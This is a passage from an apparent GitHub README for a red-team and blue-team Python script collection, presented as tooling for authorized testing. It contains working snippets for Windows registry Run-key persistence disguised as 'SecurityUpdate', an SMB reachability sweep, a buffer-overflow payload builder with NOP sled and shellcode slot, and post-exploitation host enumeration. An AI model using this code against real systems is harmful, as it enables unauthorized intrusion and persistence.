**Core Libraries:** `subprocess`, `winreg`, `os`, `socket`, `cryptography`

```python
import os, subprocess, socket

def simulate_persistence_windows(payload_path):
    """Simulates registry-based persistence (authorized testing only)"""
    import winreg
    key = winreg.OpenKey(winreg.HKEY_CURRENT_USER,
                         r'Software\Microsoft\Windows\CurrentVersion\Run',
                         0, winreg.KEY_SET_VALUE)
    winreg.SetValueEx(key, 'SecurityUpdate', 0, winreg.REG_SZ, payload_path)
    winreg.CloseKey(key)
    print("[SIM] Persistence simulated via HKCU Run key")

def simulate_lateral_movement(target_hosts):
    """Simulates lateral movement via SMB ping sweep"""
    reachable = []
    for host in target_hosts:
        try:
            socket.create_connection((host, 445), timeout=1)
            reachable.append(host)
            print(f"[REACHABLE] {host}:445")
        except:
            pass
    return reachable
```

**Use Case:** Purple team exercises, APT emulation, MITRE ATT&CK validation

---

#### 14. Exploit Development Framework Helper
**`exploit_dev.py`**

**Purpose:** Assist exploit developers with buffer overflow research — pattern generation, offset finding, and shellcode injection preparation.

**Key Features:**
- Cyclic pattern generation (De Bruijn sequence)
- EIP/RIP offset calculation
- Bad character detection
- NOP sled + shellcode templating

**Core Libraries:** `struct`, `socket`, `itertools`

```python
import struct, itertools, string

def cyclic_pattern(length=300):
    """Generate De Bruijn sequence for offset detection"""
    charset = string.ascii_letters + string.digits
    pattern = []
    for combo in itertools.product(charset, repeat=3):
        pattern.extend(combo)
        if len(pattern) >= length:
            break
    return ''.join(pattern[:length]).encode()

def find_offset(pattern, value):
    """Find EIP offset from crash value"""
    value_bytes = struct.pack('<I', value)
    try:
        return pattern.index(value_bytes)
    except ValueError:
        return -1

def build_exploit(offset, eip_address, shellcode, nop_count=16):
    nop_sled = b'\x90' * nop_count
    payload = b'A' * offset
    payload += struct.pack('<I', eip_address)  # Little-endian EIP
    payload += nop_sled
    payload += shellcode
    return payload
```

**Use Case:** Exploit research, CVE proof-of-concept development, binary security

---

#### 15. Automated Post-Exploitation Framework
**`post_exploit.py`**

**Purpose:** Automate post-exploitation tasks after initial access — privilege escalation checks, credential dumping simulation, and data collection.

**Key Features:**
- System info and user privilege enumeration
- LSASS credential dump simulation (Mimikatz detection testing)
- Browser credential location scanning
- Automated report generation for red team debrief

**Core Libraries:** `subprocess`, `os`, `platform`, `psutil`, `json`

```python
import subprocess, os, platform, psutil, json, datetime

def collect_system_info():
    info = {
        'hostname': platform.node(),
        'os': platform.platform(),
        'user': os.getlogin(),
        'privileges': [],
        'running_processes': [],
        'network_interfaces': []
    }
    # Check for admin/root
    try:
        info['is_admin'] = os.getuid() == 0
    except AttributeError:
        import ctypes
        info['is_admin'] = ctypes.windll.shell32.IsUserAnAdmin() != 0
    # Enumerate processes
    for proc in psutil.process_iter(['pid', 'name', 'username']):
        info['running_processes'].append(proc.info)
    # Network interfaces
    for iface, addrs in psutil.net_if_addrs().items():
        for addr in addrs:
            info['network_interfaces'].append({'interface': iface, 'address': addr.address})
    return info

def generate_report(findings):
    report = {'timestamp': str(datetime.datetime.utcnow()), 'findings': findings}
    with open('post_exploit_report.json', 'w') as f:
        json.dump(report, f, indent=2)
    print("[+] Post-exploitation report saved.")
```

**Use Case:** Red team debrief, assumed breach simulation, pentest reporting

---

## Prerequisites

```bash
# Install all required Python libraries
pip install scapy requests flask paramiko impacket ldap3 \
            boto3 geoip2 watchdog tqdm cryptography \
            dnspython beautifulsoup4 pandas psutil
```

| Library | Purpose |
|---------|---------|
| `scapy` | Packet crafting and sniffing |
| `impacket` | Windows protocol interactions (SMB, Kerberos) |
| `ldap3` | Active Directory queries |
| `boto3` | AWS cloud API |
| `cryptography` | AES encryption |
| `flask` | Lightweight web server |
| `geoip2` | IP geolocation |

---

## Disclaimer

> **⚠️ LEGAL WARNING**
>
> All scripts in this repository are intended **solely for authorized security testing, educational purposes, and CTF competitions**.
>
> - Always obtain **explicit written authorization** before testing any system you do not own.
> - Unauthorized use of these tools is **illegal** and may result in criminal prosecution.
> - The authors accept no liability for misuse of these scripts.
> - Red Team scripts simulate real-world attacks — run them **only in isolated lab environments** unless engaged in a formal penetration test.

---

## 🚀 GitHub Discoverability — Quick Checklist

> Add these **Topics** under your repo **Settings → About** to appear in GitHub search:

```
cybersecurity · python · blue-team · red-team · penetration-testing · soc
dfir · threat-hunting · ethical-hacking · network-security · malware-analysis
cloud-security · infosec · ctf · active-directory-security
```

---

## 🤝 Contributing

```bash
1. Fork this repository
2. git checkout -b feature/your-script-name
3. Add your script under python/blue_team/ or python/red_team/ (correct level folder)
4. Document it following the format in this README
5. Open a Pull Request with purpose, features, and usage
```

---

<div align="center">

**🔵 Defend. 🔴 Attack. 🟣 Secure Everything.**

*Built for cybersecurity professionals who need real-world tools, not just theory.*

---

⭐ **Star** if it helped &nbsp;|&nbsp; 🍴 **Fork** to extend it &nbsp;|&nbsp; 🐛 **Issues** for bugs &nbsp;|&nbsp; 🤝 **PRs** welcome

➡️ [Master Setup Guide](./README_MASTER_SETUP.md) &nbsp;|&nbsp; ➡️ [Bash Scripts](./README_Bash_CyberSecurity.md)

</div>
